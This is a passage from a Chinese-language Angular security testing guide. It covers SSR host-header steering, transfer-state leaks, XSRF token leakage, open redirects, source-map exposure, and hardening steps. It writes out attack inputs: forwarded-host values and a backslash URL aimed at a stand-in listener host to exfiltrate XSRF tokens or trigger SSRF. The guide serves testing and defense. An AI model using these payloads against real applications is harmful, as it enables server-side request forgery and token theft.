- 受影响版本（`@angular/platform-server` 的 domino 序列化）：`>=22.0.0-next.0 <22.0.7`、`>=21.0.0-next.0 <21.2.19`、`>=20.0.0-next.0 <20.3.27`、`<=19.2.25`；修复版本 `22.0.7`、`21.2.19`、`20.3.27`，`<=19.2.25` 无修复（GHSA-vpx6-8pjr-4g3v，CVE-2026-69149）[26]。

## 6.2 Host / 转发头导向 SSR 请求源

### 6.2.1 机制

在渲染期发起相对 `HttpClient` 请求的 Angular SSR 部署中，请求的 `Host` 与 `X-Forwarded-*` 头可能决定这些请求使用的基础 URL。若边缘代理不覆盖客户端提供的转发头，攻击者可以影响服务端请求的目标源 [27]。

### 6.2.2 怎么用

1. 发送一个带 `X-Forwarded-Host: listener.example`（或等价转发头）和 cache-busting 查询参数的请求。
2. 观察受控监听器是否收到服务端发起的请求；收到只能证明请求源被导向，**HTML 页面变化本身不能证明 SSRF**。
3. 检查出站请求是否携带 `Authorization` 或其他凭据，以及边缘代理是否覆盖客户端提供的转发头。
4. 代码审计追踪 `REQUEST` 派生的 URL 与相对 `HttpClient` 调用。

配置了 `allowedHosts` 时，还应在隔离目标上测试畸形双端口 `Host`，例如 `listener.example:80:80`。在受影响的 `@angular/platform-server` 版本中，严格 URL 解析器会跳过 allowlist 校验，而服务端 DOM 解析器仍接受该 host 用于相对请求解析。以监听器收到请求确认；若代理拒绝或没有发生相对服务端请求，则该情形不适用 [28]。

### 6.2.3 条件与失败场景

- 需要 SSR 渲染期发起相对 `HttpClient` 请求；纯静态 SSR 或客户端请求不满足条件。
- 需要边缘代理不覆盖客户端提供的 `Host`/`X-Forwarded-*` 头；代理覆盖时攻击不成立。
- 受影响版本（`@angular/ssr`）：`>=21.2.0-next.0 <21.2.0-rc.1`、`>=21.0.0-next.0 <21.1.5`、`>=20.0.0-next.0 <20.3.17`、`>=19.0.0-next.0 <19.2.21`、`<=18.2.21`；修复版本 `21.2.0-rc.1`、`21.1.5`、`20.3.17`、`19.2.21`，`<=18.2.21` 无修复；`@nguniversal/common` 与 `@nguniversal/express-engine` `<=16.2.0` 无修复（GHSA-x288-3778-4hhx，CVE-2026-27739）[27]。
- 双端口 `Host` 需要配置 `allowedHosts`，且目标为受影响的 `@angular/platform-server` 版本：`>=22.0.0-next.0 <22.0.0-rc.2`、`>=21.0.0-next.0 <21.2.15`、`>=20.0.0-next.0 <20.3.22`、`>=19.0.0-next.0 <19.2.23`、`<=18.2.14`；修复版本 `22.0.0-rc.2`、`21.2.15`、`20.3.22`、`19.2.23`，`<=18.2.14` 无修复（公告标 n/a）（GHSA-xrxm-cp7j-8xf6，CVE-2026-50168）[28]。
- 只看到 HTML 变化不能下 SSRF 结论，必须确认受控监听器收到服务端请求。

## 6.3 Server-Rendered HTML 中的 Transfer State

### 6.3.1 机制

Angular 的 hydration transfer cache 会把 SSR 期间 `HttpClient` 的响应序列化进 `<script id="ng-state">`。在认证页面上，原始响应中的这段脚本可能包含页面未渲染的字段；若共享缓存把一个账号的 HTML 发给另一个账号，序列化状态可泄露第一个账号的响应。受影响的层级 `HttpClient` 配置使用 `withRequestsMadeViaParent()` 时，父拦截器可能在子缓存决策之后才添加凭据，导致响应被缓存 [29]。

### 6.3.2 怎么用

1. 读取认证页面的原始 HTTP 响应，定位 `<script id="ng-state">`。
2. 用两个账号与一个匿名请求分别获取同一页面，比较序列化状态。
3. 寻找可见页面没有渲染的字段；若共享缓存把 A 账号的 HTML 提供给 B，则检查序列化状态是否包含 A 的响应。
4. 审查 `withRequestsMadeViaParent()` 层级拦截器：确认父拦截器添加凭据的时机与子缓存决策的先后。
5. 验证实际响应头与缓存行为，不要把 `ng-state` 的存在本身当作漏洞。

通用 SSR 数据端点与缓存流程参见源仓库的 `ssr-meta-frameworks.md` 页面（待建；目标库尚未建立）。

### 6.3.3 条件与失败场景

- 需要 SSR 与 hydration transfer cache；纯 CSR 页面没有 `ng-state`。
- 需要共享缓存或层级拦截器配置使一个账号的响应进入另一个账号可见的 HTML；缓存按用户隔离时不成立。
- 需要认证页面把敏感响应序列化进 transfer state；匿名页面或已剔除敏感字段的页面不构成泄露。
- 受影响版本（`@angular/common`）：`>=22.0.0 <22.1.1`、`>=21.0.0 <21.2.20`、`>=20.0.0 <20.3.28`、`<=19.2.25`；修复版本 `22.1.1`、`21.2.20`、`20.3.28`，`<=19.2.25` 已停止支持、不修复（GHSA-p297-fm68-3q8c，CVE-2026-88059）[29]。

---

# 0x07 XSRF 令牌与 URL 解析差异

## 7.1 XSRF 令牌外泄

### 7.1.1 机制

Angular `HttpClient` 通常只对同源的变更请求附加 XSRF 头。在受影响版本中，其绝对 URL 判断使用正则表达式，与浏览器 URL 解析器不一致：浏览器把反斜杠当作斜杠，可能发出跨源请求，而拦截器仍认为目标是同源并附上 `X-XSRF-TOKEN` [30]。

### 7.1.2 怎么用

如果应用把攻击者可控的 URL 传给 `HttpClient.post()` 或其他变更方法，可尝试 `/\listener.example/path` 这样的 URL，并在监听器观察请求。浏览器会把反斜杠解析为斜杠并发出跨源请求，拦截器则可能附上 `X-XSRF-TOKEN`。跨源请求与自定义头需要监听器在 CORS 预检中允许该 origin 与头；没有该许可，浏览器不会发出携带令牌的请求。可与普通的 `//listener.example/path` 对比，后者应被拦截器识别为跨源。

（源文此处为字面双反斜杠，按叙述写作单反斜杠；公告示例为 `/\evil.example/x`（单反斜杠）[30]。）

### 7.1.3 条件与失败场景

- 需要应用把攻击者可控 URL 传入会变更状态的 `HttpClient` 方法；URL 完全由服务端固定时不成立。
- 需要监听器的 CORS 预检允许攻击者 origin 与 `X-XSRF-TOKEN` 自定义头；否则浏览器拦截带令牌的请求。
- 需要受影响版本（`@angular/common`）：`>=21.0.0 <21.0.3`、`>=20.0.0 <20.3.34`、`<=19.2.25`；修复版本 `21.0.3`、`20.3.34`，`<=19.2.25` 已停止支持、不修复（GHSA-jfgx-762w-99vr，CVE-2026-111753）[30]。
- 若应用对 URL 做同源/白名单校验，或对比的 `//listener.example/path` 被正确识别为跨源，则该绕过不成立。

---

# 0x08 开放重定向

## 8.1 DOM 接口

### 8.1.1 机制

按 W3C 文档，现代浏览器把 `window.location` 与 `document.location` 视为别名，因此二者的一些方法与属性实现相近 [4]。当应用把可控值交给这些对象时，可能形成开放重定向；`window.open()` 还可能成为 XSS 或开放重定向的机会。

### 8.1.2 怎么用

`window.location.href`（以及 `document.location.href`）：

```tsx
//app.component.ts
...
export class AppComponent {
    goToUrl(): void {
      window.location.href = "https://google.com/about"
    }
}

//app.component.html
<button type="button" (click)="goToUrl()">Click me!</button>
```

`window.location.assign()`（以及 `document.location.assign()`）会让窗口加载并显示指定 URL 的文档：

```tsx
//app.component.ts
...
export class AppComponent {
    goToUrl(): void {
      window.location.assign("https://google.com/about")
    }
}
```

`window.location.replace()` 用提供的 URL 资源替换当前资源；与 `assign()` 不同，`replace()` 之后当前页不会保存在会话历史中，但同样可能被利用为开放重定向：

```tsx
//app.component.ts
...
export class AppComponent {
    goToUrl(): void {
      window.location.replace("http://google.com/about")
    }
}
```

`window.open()` 接收 URL，并在新标签页或窗口中加载该资源：

```tsx
//app.component.ts
...
export class AppComponent {
    goToUrl(): void {
      window.open("https://google.com/about", "_blank")
    }
}
```

### 8.1.3 条件与失败场景

- 需要应用把用户可控值赋给 `location.href`、`assign()`、`replace()` 或 `window.open()`；示例 URL 固定为 `google.com`，真实测试要把输入流替换为回连地址。
- `replace()` 与 `assign()` 的差异只在会话历史：两者都能完成跳转，不能把「不回退」误认为不可利用。
- 若应用对跳转目标做域名白名单或只允许相对路径，则开放重定向不成立。

## 8.2 Angular 类

### 8.2.1 机制

按 Angular 文档，Angular 的 `Document` 与 DOM document 相同，因此可对 DOM document 使用常见向量来利用客户端漏洞。`Document.location` 的属性与方法可能是开放重定向 sink [4] [19]。

Angular 的 `Location` 服务用于与浏览器当前 URL 交互，提供 `go()`、`replaceState()`、`prepareExternalUrl()` 等方法；研究阶段未发现可用于跳转到外部域的有效向量。`Router` 主要用于同域导航，不引入额外漏洞 [4] [20] [21]。

### 8.2.2 怎么用

`Document.location` 示例 [4]：

```tsx
//app.component.ts
import { Component, Inject } from '@angular/core';
import { DOCUMENT } from '@angular/common';

@Component({
  selector: 'app-root',
  templateUrl: './app.component.html',
  styleUrls: ['./app.component.css']
})
export class AppComponent {
  constructor(@Inject(DOCUMENT) private document: Document) { }

  goToUrl(): void {
      this.document.location.href = 'https://google.com/about';
  }
}

//app.component.html
<button type="button" (click)="goToUrl()">Click me!</button>
```

`Location` 示例 [4]：

```tsx
//app.component.ts
import { Component, Inject } from '@angular/core';
import {Location, LocationStrategy, PathLocationStrategy} from '@angular/common';

@Component({
  selector: 'app-root',
  templateUrl: './app.component.html',
  styleUrls: ['./app.component.css'],
  providers: [Location, {provide: LocationStrategy, useClass: PathLocationStrategy}],
})
export class AppComponent {
  location: Location;
  constructor(location: Location) {
    this.location = location;
  }
  goToUrl(): void {
   console.log(this.location.go("http://google.com/about"));
  }
}
```

结果：`http://localhost:4200/http://google.com/about`

`Router` 的 `redirectTo` 示例 [4]：

```jsx
//app-routing.module.ts
const routes: Routes = [
{ path: '', redirectTo: 'https://google.com', pathMatch: 'full' }]
```

结果：`http://localhost:4200/https:`

以下方法同样在域范围内导航：

```jsx
const routes: Routes = [ { path: '', redirectTo: 'ROUTE', pathMatch: 'prefix' } ]
this.router.navigate(['PATH'])
this.router.navigateByUrl('URL')
```

### 8.2.3 条件与失败场景

- `Document.location` 需要应用注入 `DOCUMENT` 并把可控值赋给 `location`；这是与 DOM `document.location` 等价的 sink。
- `Location` 的 `go()`、`replaceState()`、`prepareExternalUrl()` 会把外部 URL 拼接到应用 base URL 之后，示例结果为 `http://localhost:4200/http://google.com/about`，不能直接跳到外部域。
- `Router` 的 `redirectTo` 也只做域内解析；外部 URL 的结果是 `http://localhost:4200/https:`，`navigate()` 与 `navigateByUrl()` 同样限制在域内。
- 上述负结果依赖于应用使用默认 `PathLocationStrategy` 与 base href；自定义 location strategy 或服务端重定向需要另行测试。

---

# 0x09 Source map 与源码泄露

## 9.1 Source map 配置与泄露

### 9.1.1 机制

Angular 按 `tsconfig.json` 把 TypeScript 编译为 JavaScript，并按 `angular.json` 构建项目。`sourceMap` 选项控制是否生成 source map，并分别控制 scripts、styles、vendor 代码与 hidden map 引用 [2] [8]。

```json
"sourceMap": {
	"scripts": true,
	"styles": true,
	"vendor": false,
	"hidden": false
}
```

source map 通过把生成文件映射回原始源码来支持调试。生产环境公开的 map 会泄露原本隐藏的源码，使分析更容易；如果 map 不可得，审查者仍可检查编译后的 JavaScript 中的不安全模式 [2]。

编译后的 Angular JavaScript 可在浏览器开发者工具 Sources（或 Debugger）中看到，常见文件名是 `[id].main.js`，可能以 `//# sourceMappingURL=[id].main.js.map` 结尾；把 **`hidden`** 设为 **`true`** 会省略该指针，但仍可为私有错误上报流程生成 map。禁用脚本 source map 只是阻止获取 map，不阻止获取编译后的 JavaScript。也可以在构建时用 `ng build --source-map` 启用 source map [2]。

### 9.1.2 怎么用

1. 在浏览器开发者工具 Sources/Debugger 中找到 `[id].main.js` 或同类编译产物。
2. 查看文件末尾是否有 `//# sourceMappingURL=...` 指针；有则直接请求对应 `.map`。
3. 若 `hidden` 为 `true` 且指针缺失，按构建产物命名猜测并尝试请求 `.map`；hidden 只去掉指针，不保证不生成或不部署 map。
4. 若 map 不可得，直接检索编译后 JavaScript 中的接口路径、路由与不安全的 DOM 调用。
5. 在授权测试中可用 `ng build --source-map` 对照本地构建，判断线上产物是否包含 map。

### 9.1.3 条件与失败场景

- 需要生产环境部署了 source map（`scripts` 或 `styles` 为 true，或构建时显式启用）；仅关闭 `vendor` 或设置 `hidden` 不能完全消除风险。
- `hidden: true` 只是不输出 `sourceMappingURL` 指针，map 仍可能生成并被部署；需要实际请求验证。
- 禁用脚本 source map 后，仍可从 `main.js` 分析编译产物，只是可读性下降。
- 若 map 文件返回 404、需要认证或被部署流程剔除，则源码泄露不成立。

---

# 0x0A 防御与工具

## A.1 检测

### A.1.1 审查清单与验证方法

| 检查项 | 验证方法 | 不通过的信号 | 对应章节 |
|---|---|---|---|
| 客户端框架边界 | 找出仅由前端执行的校验，直接调用对应服务端 API | 服务端缺少独立校验，绕过浏览器即可操作 | 2.2 |
| 脚本 source map | DevTools 查看 `[id].main.js` 末尾指针；请求 `.map` | 生产环境可取到 map 或源码 | 0x09 |
| 输入插值与净化 | 枚举 `{{}}`、`[innerHTML]`、`[href]`、`[src]`、`[style]` 等绑定 | 不可信值未净化直接进入绑定 | 0x04 |
| 模板控制权 | 检查 `template:` 拼接、运行时编译与动态组件路径 | 用户输入进入模板字符串并被编译 | 0x05 |
| 安全上下文 | 检查 `sanitizer.sanitize()` 的 context 与数据用途 | URL 净化器用于 HTML，或反之 | 3.1 |
| `BypassSecurity*` | grep `bypassSecurityTrust` 并回溯数据来源 | 不可信输入路径上出现 bypass 调用 | 3.1 |
| DOM sink | grep `ElementRef`、`nativeElement`、`Renderer2`、`document.`、`jQuery`/`$(` | 不可信输入可达直接 DOM 操作 | 4.2–4.4 |
| SSR 产物 | 对比原始 HTTP 响应与水合后 DOM；检查 `ng-state`；测试转发头 | 序列化状态含敏感字段，或转发头影响请求源 | 0x06 |
| XSRF | 审查 `HttpClient` 变更请求的 URL 来源与 CORS 配置 | 可控 URL 进入变更请求且拦截器附加令牌 | 0x07 |
| 跳转 sink | 枚举 `location.href`、`assign()`、`replace()`、`window.open()`、`Document.location` | 可控值直接赋给跳转 API | 0x08 |

### A.1.2 SSR 与令牌的专项验证

- 对 SSR 页面，先保存原始 HTTP 响应，再在浏览器水合后取 DOM，比较 fallback 元素与 `ng-state` 的内容。
- 对 XSRF，先确认同源请求会带 `X-XSRF-TOKEN`，再用可控 URL 或跨源监听器观察该头是否被附加；注意 CORS 预检必须允许对应 origin 与头。
- 对模板注入，确认输入是否进入运行时编译路径；普通插值不应被当作模板执行。

## A.2 加固

| 措施 | 理由 |
|---|---|
| 生产环境禁用脚本 source map（`sourceMap.scripts=false`）；`hidden=true` 只去指针，不能代替禁用 | 防止 TypeScript 源码与接口泄露 |
| 不对不可信输入使用任何 `BypassSecurity*` 方法 | 这些方法显式跳过 Angular 净化 |
| 按数据的实际用途选择 `SecurityContext`；HTML 内容用 `SecurityContext.HTML`，URL 用 `URL` | 安全上下文错配会使净化失效 |
| 不把不可信输入传给 `ElementRef.nativeElement`、`Renderer2.setAttribute/setProperty`、`Document` 或 jQuery 的 HTML sink | 这些 sink 不继承 Angular 模板净化 |
| 确保用户无法控制服务端或客户端模板；运行时编译路径不拼接用户输入 | 防止模板注入与代码执行 |
| 边缘代理覆盖客户端提供的 `Host` 与 `X-Forwarded-*` 头，并严格校验 `allowedHosts`（基于机制推导） | 防止 SSR 请求源被导向攻击者监听器 |
| SSR 缓存按认证状态隔离，敏感响应不进入共享缓存；审慎使用 `withRequestsMadeViaParent()`（基于机制推导） | 防止 transfer state 跨账号泄露 |
| 不把攻击者可控 URL 传入会变更状态的 `HttpClient` 方法，CORS 不放开不必要的自定义头（基于机制推导） | 防止 XSRF 令牌被发往攻击者源 |
| 对 SSR fallback 元素内的动态文本做转义，并审查序列化结果（基于机制推导） | 防止 fallback 原始内容序列化 XSS |
| 对跳转目标使用域名白名单或仅允许相对路径（基于机制推导） | 防止开放重定向 |
| 部署 CSP 与 Trusted Types（基于机制推导） | 降低 XSS 落地与脚本执行面 |
| 跟踪 Angular 安全公告并升级到修复版本 | 修复净化 schema、SSR 与 XSRF 相关缺陷 |
| 服务端保留独立的鉴权、输入校验与输出编码 | Angular 是客户端框架，不提供服务端保护 [5] |

## A.3 工具

- 浏览器开发者工具：Sources/Debugger 查看 `main.js` 与 source map，Network 观察 XSRF 头与 SSR 请求。
- curl：获取原始 HTTP 响应、提取 `ng-state`、构造 `Host`/`X-Forwarded-*` 请求。
- Burp Suite：拦截与修改绑定值、观察 CORS 预检与跳转请求。

## 参考资料

- [1] Angular：https://angular.dev/
- [2] Angular Security: The Definitive Guide (Part 1)：https://lsgeurope.com/post/angular-security-the-definitive-guide-part-1
- [3] Angular Security: The Definitive Guide (Part 2)：https://lsgeurope.com/post/angular-security-the-definitive-guide-part-2
- [4] Angular Security: The Definitive Guide (Part 3)：https://lsgeurope.com/post/angular-security-the-definitive-guide-part-3
- [5] Angular Security: Checklist：https://lsgeurope.com/post/angular-security-checklist
- [6] Workspace and project file structure：https://angular.io/guide/file-structure
- [7] Introduction to components and templates：https://angular.io/guide/architecture-components
- [8] Source map configuration：https://angular.io/guide/workspace-config#source-map-configuration
- [9] Binding syntax：https://angular.io/guide/binding-syntax
- [10] Sanitization and security contexts：https://angular.io/guide/security#sanitization-and-security-contexts
- [11] GitHub - angular/dom_security_schema.ts：https://github.com/angular/angular/blob/main/packages/compiler/src/schema/dom_security_schema.ts
- [12] XSS in Angular and AngularJS：https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/XSS%20Injection/5%20-%20XSS%20in%20Angular.md
- [13] Angular Universal：https://angular.io/guide/universal（现 302 至 https://v17.angular.io/guide/ssr）
- [14] Angular ElementRef：https://angular.io/api/core/ElementRef
- [15] Angular Renderer2：https://angular.io/api/core/Renderer2
- [16] Renderer2 Example: Manipulating DOM in Angular - TekTutorialsHub：https://www.tektutorialshub.com/angular/renderer2-angular/
- [17] jQuery API Documentation：http://api.jquery.com/
- [18] How To Use jQuery With Angular (When You Absolutely Have To)：原链接已失效（blog.bitsrc.io 现重定向至 https://bit.cloud/blog，目标文章 404）；相关结论以 [4] 为准
- [19] Angular Document：https://angular.io/api/common/DOCUMENT
- [20] Angular Location：https://angular.io/api/common/Location
- [21] Angular Router：https://angular.io/api/router/Router
- [22] Angular Context: Easy Data-Binding for Nested Component Trees and the Router Outlet：https://medium.com/angular-in-depth/angular-context-easy-data-binding-for-nested-component-trees-and-the-router-outlet-a977efacd48
- [23] DOM XSS：https://book.hacktricks.wiki/en/pentesting-web/xss-cross-site-scripting/dom-xss.html
- [24] Angular advisory - SVG script URL binding sanitizer gap：https://github.com/angular/angular/security/advisories/GHSA-jrmj-c5cx-3cw6
- [25] Angular advisory - i18n attribute bindings bypass URL sanitization：https://github.com/angular/angular/security/advisories/GHSA-g93w-mfhg-p222
- [26] Angular advisory - SSR fallback raw-content serialization XSS：https://github.com/angular/angular/security/advisories/GHSA-vpx6-8pjr-4g3v
- [27] Angular CLI advisory - SSR origin steering through Host and forwarded headers：https://github.com/angular/angular-cli/security/advisories/GHSA-x288-3778-4hhx
- [28] Angular advisory - double-port URL parser differential：https://github.com/angular/angular/security/advisories/GHSA-xrxm-cp7j-8xf6
- [29] Angular advisory - transfer-cache leak with parent HTTP requests：https://github.com/angular/angular/security/advisories/GHSA-p297-fm68-3q8c
- [30] Angular advisory - XSRF token leakage through URL parsing differences：https://github.com/angular/angular/security/advisories/GHSA-jfgx-762w-99vr
- 本地参考：`ssr-meta-frameworks.md`（待建；目标库尚未建立）
